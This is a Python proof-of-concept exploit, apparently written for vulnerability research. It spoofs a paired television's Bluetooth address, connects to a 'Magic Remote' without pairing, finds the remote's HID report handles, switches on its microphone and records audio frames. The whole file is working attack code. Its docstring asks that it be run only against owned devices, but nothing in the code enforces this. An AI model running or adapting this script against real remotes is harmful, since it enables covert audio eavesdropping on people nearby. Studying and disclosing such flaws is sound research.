#!/usr/bin/env python3
"""Start the Magic Remote microphone through a raw BlueZ ATT channel socket.

Run only against a remote and television you own.  The script never pairs and
does not use a stored key.  It has two phases:

  discover  derive the 0xF9 FEATURE and 0xFE INPUT handles from the remote's
            own Report Reference descriptors, then save a profile JSON.
  capture   load that profile, send the keepalive immediately after connect,
            start the microphone, validate mSBC frames, and stop it.

Splitting the phases matters on MR22N.  gatttool can lose the link before its
queued ATT writes land.  The capture phase must know the derived handle before
it connects so its first ATT write can be the keepalive.
"""

import argparse
import ctypes
import errno
import json
import os
import select
import signal
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path

AF_BLUETOOTH = 31
BTPROTO_L2CAP = 0
ATT_CID = 4
BDADDR_LE_PUBLIC = 1
ATT_ERROR = 0x01
ATT_EXCHANGE_MTU_REQ = 0x02
ATT_EXCHANGE_MTU_RSP = 0x03
ATT_READ_BY_TYPE_REQ = 0x08
ATT_READ_BY_TYPE_RSP = 0x09
ATT_WRITE_REQ = 0x12
ATT_WRITE_RSP = 0x13
ATT_HANDLE_NOTIFY = 0x1B
ATT_HANDLE_IND = 0x1D
ATT_WRITE_CMD = 0x52
ATT_ECODE_ATTR_NOT_FOUND = 0x0A

ERRORS = {
    0x01: "Invalid Handle",
    0x02: "Read Not Permitted",
    0x03: "Write Not Permitted",
    0x05: "Insufficient Authentication",
    0x06: "Request Not Supported",
    0x08: "Insufficient Authorization",
    0x0A: "Attribute Not Found",
    0x0E: "Unlikely Error",
    0x0F: "Insufficient Encryption",
    0x11: "Insufficient Resources",
}


class SockAddrL2(ctypes.Structure):
    _fields_ = [
        ("family", ctypes.c_ushort),
        ("psm", ctypes.c_ushort),
        ("bdaddr", ctypes.c_ubyte * 6),
        ("cid", ctypes.c_ushort),
        ("bdaddr_type", ctypes.c_ubyte),
    ]


class AttFailure(Exception):
    def __init__(self, request_opcode, handle, code):
        self.request_opcode = request_opcode
        self.handle = handle
        self.code = code
        super().__init__(
            f"ATT error for opcode 0x{request_opcode:02x}, handle "
            f"0x{handle:04x}: 0x{code:02x} {ERRORS.get(code, 'unknown')}"
        )


def address_bytes(text):
    return bytes(int(part, 16) for part in reversed(text.split(":")))


def sockaddr(address, address_type):
    out = SockAddrL2()
    out.family = AF_BLUETOOTH
    out.psm = 0
    out.cid = ATT_CID
    out.bdaddr_type = address_type
    for index, value in enumerate(address_bytes(address)):
        out.bdaddr[index] = value
    return out


def normalize_address(value):
    parts = value.upper().split(":")
    if len(parts) != 6 or any(len(part) != 2 for part in parts):
        raise ValueError(f"invalid Bluetooth address: {value}")
    int("".join(parts), 16)
    return ":".join(parts)


def require_never_bonded(remote, allow_bonded):
    result = subprocess.run(
        ["bluetoothctl", "devices", "Bonded"],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        check=False,
    )
    if result.returncode != 0:
        raise SystemExit(f"bluetoothctl bond check failed: {result.stderr.strip()}")
    bonded = remote.upper() in result.stdout.upper()
    print("local bond database:")
    print(result.stdout.rstrip() or "  (empty)")
    if bonded and not allow_bonded:
        raise SystemExit(
            f"refusing: {remote} is bonded on this host; use a never-bonded host "
            "or pass --allow-bonded-host (the result then does not show "
            "access without a bond)"
        )


def require_spoofed_source(adapter, source):
    result = subprocess.run(
        ["hciconfig", adapter],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        check=False,
    )
    if result.returncode != 0:
        raise SystemExit(f"hciconfig failed: {result.stderr.strip()}")
    if source.upper() not in result.stdout.upper():
        raise SystemExit(
            f"{adapter} is not using television address {source}; set the adapter "
            "address before running this PoC"
        )


def start_btmon(path):
    if not path:
        return None
    destination = Path(path)
    destination.parent.mkdir(parents=True, exist_ok=True)
    proc = subprocess.Popen(
        ["btmon", "-w", str(destination)],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        text=True,
    )
    time.sleep(0.3)
    if proc.poll() is not None:
        detail = proc.stderr.read().strip() if proc.stderr else ""
        raise SystemExit(f"btmon failed to start: {detail}")
    return proc


def stop_btmon(proc):
    if not proc:
        return
    proc.send_signal(signal.SIGINT)
    try:
        proc.wait(timeout=3)
    except subprocess.TimeoutExpired:
        proc.terminate()
        proc.wait(timeout=3)


class AttClient:
    def __init__(self, source, remote, timeout):
        libc = ctypes.CDLL("libc.so.6", use_errno=True)
        fd = libc.socket(AF_BLUETOOTH, socket.SOCK_SEQPACKET, BTPROTO_L2CAP)
        if fd < 0:
            code = ctypes.get_errno()
            raise OSError(code, os.strerror(code))
        local = sockaddr(source, BDADDR_LE_PUBLIC)
        if libc.bind(fd, ctypes.byref(local), ctypes.sizeof(local)) != 0:
            code = ctypes.get_errno()
            os.close(fd)
            raise OSError(code, f"bind({source}): {os.strerror(code)}")
        self.sock = socket.socket(
            fileno=fd, family=AF_BLUETOOTH, type=socket.SOCK_SEQPACKET
        )
        self.sock.setblocking(False)
        peer = sockaddr(remote, BDADDR_LE_PUBLIC)
        result = libc.connect(fd, ctypes.byref(peer), ctypes.sizeof(peer))
        code = ctypes.get_errno()
        if result != 0 and code not in (errno.EINPROGRESS, errno.EAGAIN):
            self.sock.close()
            raise OSError(code, f"connect({remote}): {os.strerror(code)}")
        _, writable, _ = select.select([], [self.sock], [], timeout)
        if not writable:
            self.sock.close()
            raise TimeoutError(
                "connection timeout; press a remote button during its solicitation window"
            )
        code = self.sock.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
        if code:
            self.sock.close()
            raise OSError(code, f"connect({remote}): {os.strerror(code)}")
        self.sock.setblocking(True)
        self.sock.settimeout(2.0)
        self.notifications = []

    def close(self):
        self.sock.close()

    def send(self, packet):
        self.sock.send(packet)

    def receive(self, timeout):
        self.sock.settimeout(timeout)
        try:
            return self.sock.recv(512)
        except socket.timeout:
            return None

    def record_async(self, packet):
        if packet and packet[0] in (ATT_HANDLE_NOTIFY, ATT_HANDLE_IND):
            if len(packet) >= 3:
                handle = struct.unpack_from("<H", packet, 1)[0]
                self.notifications.append((handle, packet[3:]))
            return True
        return False

    def transact(self, packet, expected, timeout=2.0):
        request_opcode = packet[0]
        self.send(packet)
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            reply = self.receive(max(0.01, deadline - time.monotonic()))
            if reply is None:
                break
            if self.record_async(reply):
                continue
            if reply[0] == ATT_ERROR:
                if len(reply) < 5:
                    raise RuntimeError(f"short ATT error: {reply.hex()}")
                failed_opcode = reply[1]
                handle = struct.unpack_from("<H", reply, 2)[0]
                code = reply[4]
                if failed_opcode != request_opcode:
                    raise RuntimeError(
                        "ATT reply desynchronization: error for opcode "
                        f"0x{failed_opcode:02x} while waiting for 0x{request_opcode:02x}"
                    )
                raise AttFailure(failed_opcode, handle, code)
            if reply[0] != expected:
                raise RuntimeError(
                    "ATT reply desynchronization: expected opcode "
                    f"0x{expected:02x}, got 0x{reply[0]:02x}: {reply.hex()}"
                )
            return reply
        raise TimeoutError(f"no ATT reply for opcode 0x{request_opcode:02x}")

    def write_request(self, handle, value):
        packet = bytes([ATT_WRITE_REQ]) + struct.pack("<H", handle) + value
        return self.transact(packet, ATT_WRITE_RSP)

    def write_command(self, handle, value):
        self.send(bytes([ATT_WRITE_CMD]) + struct.pack("<H", handle) + value)

    def read_by_type(self, uuid):
        start = 1
        rows = []
        while start <= 0xFFFF:
            packet = bytes([ATT_READ_BY_TYPE_REQ]) + struct.pack(
                "<HHH", start, 0xFFFF, uuid
            )
            try:
                reply = self.transact(packet, ATT_READ_BY_TYPE_RSP)
            except AttFailure as failure:
                if failure.code == ATT_ECODE_ATTR_NOT_FOUND:
                    break
                raise
            if len(reply) < 2:
                raise RuntimeError(f"short Read By Type response: {reply.hex()}")
            length = reply[1]
            if length < 3 or (len(reply) - 2) % length:
                raise RuntimeError(f"malformed Read By Type response: {reply.hex()}")
            last = None
            for offset in range(2, len(reply), length):
                row = reply[offset : offset + length]
                handle = struct.unpack_from("<H", row, 0)[0]
                rows.append((handle, row[2:]))
                last = handle
            if last is None or last == 0xFFFF:
                break
            start = last + 1
        return rows


def exchange_mtu(client):
    response = client.transact(
        bytes([ATT_EXCHANGE_MTU_REQ]) + struct.pack("<H", 158),
        ATT_EXCHANGE_MTU_RSP,
    )
    mtu = struct.unpack_from("<H", response, 1)[0]
    print(f"peer ATT MTU: {mtu}")
    if mtu < 158:
        raise RuntimeError(f"ATT MTU {mtu} is too small for complete audio packets")


def discover(args):
    client = AttClient(args.source, args.remote, args.connect_timeout)
    try:
        exchange_mtu(client)
        characteristic_rows = client.read_by_type(0x2803)
        characteristics = []
        for declaration, value in characteristic_rows:
            if len(value) < 5:
                raise RuntimeError(
                    f"short characteristic declaration at 0x{declaration:04x}"
                )
            characteristics.append(
                {
                    "declaration_handle": declaration,
                    "properties": value[0],
                    "value_handle": struct.unpack_from("<H", value, 1)[0],
                    "uuid_le": value[3:].hex(),
                }
            )
        report_rows = client.read_by_type(0x2908)
        reports = []
        for descriptor, value in report_rows:
            if len(value) != 2:
                raise RuntimeError(
                    f"unexpected Report Reference length at 0x{descriptor:04x}"
                )
            preceding = [
                row for row in characteristics if row["value_handle"] < descriptor
            ]
            if not preceding:
                raise RuntimeError(
                    f"no characteristic precedes Report Reference 0x{descriptor:04x}"
                )
            characteristic = max(preceding, key=lambda row: row["value_handle"])
            reports.append(
                {
                    "descriptor_handle": descriptor,
                    "report_id": value[0],
                    "report_type": value[1],
                    "value_handle": characteristic["value_handle"],
                }
            )
        command = [
            row
            for row in reports
            if row["report_id"] == 0xF9 and row["report_type"] == 3
        ]
        audio = [
            row
            for row in reports
            if row["report_id"] == 0xFE and row["report_type"] == 1
        ]
        if len(command) != 1 or len(audio) != 1:
            raise RuntimeError(
                f"expected one F9 FEATURE and one FE INPUT report, got {reports}"
            )
        cccd_rows = client.read_by_type(0x2902)
        audio_cccd = [
            handle
            for handle, _ in cccd_rows
            if audio[0]["value_handle"] < handle < audio[0]["descriptor_handle"]
        ]
        profile = {
            "remote": args.remote,
            "source_television_address": args.source,
            "command_report": command[0],
            "audio_report": audio[0],
            "audio_cccd_handle": audio_cccd[0] if len(audio_cccd) == 1 else None,
            "derived_from_remote": True,
        }
        Path(args.profile).write_text(json.dumps(profile, indent=2) + "\n")
        print(json.dumps(profile, indent=2))
        print(f"saved derived profile: {args.profile}")
    finally:
        client.close()


def validate_audio(values, raw_path):
    allowed_h2 = {b"\x01\x08", b"\x01\x38", b"\x01\xc8", b"\x01\xf8"}
    packets = 0
    frames = 0
    bad = []
    h2 = []
    raw = bytearray()
    for index, value in enumerate(values):
        if len(value) != 123:
            bad.append({"packet": index, "reason": f"length {len(value)}"})
            continue
        packets += 1
        for offset in (3, 63):
            header = value[offset : offset + 2]
            frame = value[offset + 2 : offset + 59]
            h2.append(header.hex())
            if header not in allowed_h2:
                bad.append(
                    {"packet": index, "offset": offset, "reason": f"H2 {header.hex()}"}
                )
                continue
            if len(frame) != 57 or frame[0] != 0xAD:
                bad.append(
                    {
                        "packet": index,
                        "offset": offset,
                        "reason": f"sync {frame[:1].hex()} length {len(frame)}",
                    }
                )
                continue
            frames += 1
            raw.extend(frame)
    if raw_path:
        Path(raw_path).write_bytes(raw)
    return {
        "notifications_123_bytes": packets,
        "valid_msbc_frames": frames,
        "bad_frames_or_packets": bad,
        "h2_first_eight": h2[:8],
        "raw_msbc_path": raw_path,
    }


def capture(args):
    profile = json.loads(Path(args.profile).read_text())
    if normalize_address(profile["remote"]) != args.remote:
        raise SystemExit("profile remote does not match --remote")
    command_handle = profile["command_report"]["value_handle"]
    audio_handle = profile["audio_report"]["value_handle"]
    client = AttClient(args.source, args.remote, args.connect_timeout)
    started = False
    try:
        print(f"link up; immediate keepalive to derived handle 0x{command_handle:04x}")
        client.write_command(command_handle, b"\x05")
        exchange_mtu(client)
        cccd = profile.get("audio_cccd_handle")
        cccd_result = "not present in derived profile"
        if cccd:
            try:
                client.write_request(cccd, b"\x01\x00")
                cccd_result = "accepted"
            except AttFailure as failure:
                cccd_result = str(failure)
        print(f"CCCD write: {cccd_result}; capture continues because MR22N notifies without it")
        client.write_request(command_handle, b"\x03")
        started = True
        start = time.monotonic()
        next_keepalive = start
        while time.monotonic() - start < args.seconds:
            now = time.monotonic()
            if now >= next_keepalive:
                client.write_command(command_handle, b"\x05")
                next_keepalive = now + args.keepalive_interval
            packet = client.receive(min(0.2, max(0.01, next_keepalive - now)))
            if packet:
                if not client.record_async(packet):
                    raise RuntimeError(f"unexpected asynchronous ATT packet: {packet.hex()}")
        client.write_request(command_handle, b"\x04")
        started = False
        audio_values = [
            value for handle, value in client.notifications if handle == audio_handle
        ]
        result = {
            "remote": args.remote,
            "source_television_address": args.source,
            "host_remote_bond_allowed": args.allow_bonded_host,
            "command_handle": command_handle,
            "audio_handle": audio_handle,
            "capture_seconds": args.seconds,
            "keepalive_interval_seconds": args.keepalive_interval,
            "cccd_write": cccd_result,
            "audio": validate_audio(audio_values, args.raw_msbc),
        }
        if args.summary:
            Path(args.summary).write_text(json.dumps(result, indent=2) + "\n")
        print(json.dumps(result, indent=2))
        if result["audio"]["valid_msbc_frames"] == 0:
            raise SystemExit("no valid mSBC frames received")
        if result["audio"]["bad_frames_or_packets"]:
            raise SystemExit("received malformed audio packets; inspect the capture")
    finally:
        if started:
            try:
                client.write_command(command_handle, b"\x04")
            except Exception:
                pass
        client.close()


def parse_args():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("phase", choices=("discover", "capture"))
    parser.add_argument("--remote", required=True, type=normalize_address)
    parser.add_argument(
        "--source",
        required=True,
        type=normalize_address,
        help="public Bluetooth address of the paired television, already set on the adapter",
    )
    parser.add_argument("--adapter", default="hci0")
    parser.add_argument("--profile", default="0048-profile.json")
    parser.add_argument("--btmon", help="write a btsnoop capture with btmon -w")
    parser.add_argument("--connect-timeout", type=float, default=60.0)
    parser.add_argument("--seconds", type=float, default=8.0)
    parser.add_argument("--keepalive-interval", type=float, default=0.4)
    parser.add_argument("--raw-msbc", help="optional raw concatenated 57-byte mSBC frames")
    parser.add_argument("--summary", default="0048-result.json")
    parser.add_argument("--allow-bonded-host", action="store_true")
    args = parser.parse_args()
    if not 0.1 <= args.keepalive_interval < 1.5:
        parser.error("--keepalive-interval must be at least 0.1 and below 1.5 seconds")
    return args


def main():
    args = parse_args()
    require_never_bonded(args.remote, args.allow_bonded_host)
    require_spoofed_source(args.adapter, args.source)
    monitor = start_btmon(args.btmon)
    try:
        if args.phase == "discover":
            discover(args)
        else:
            capture(args)
    finally:
        stop_btmon(monitor)


if __name__ == "__main__":
    main()
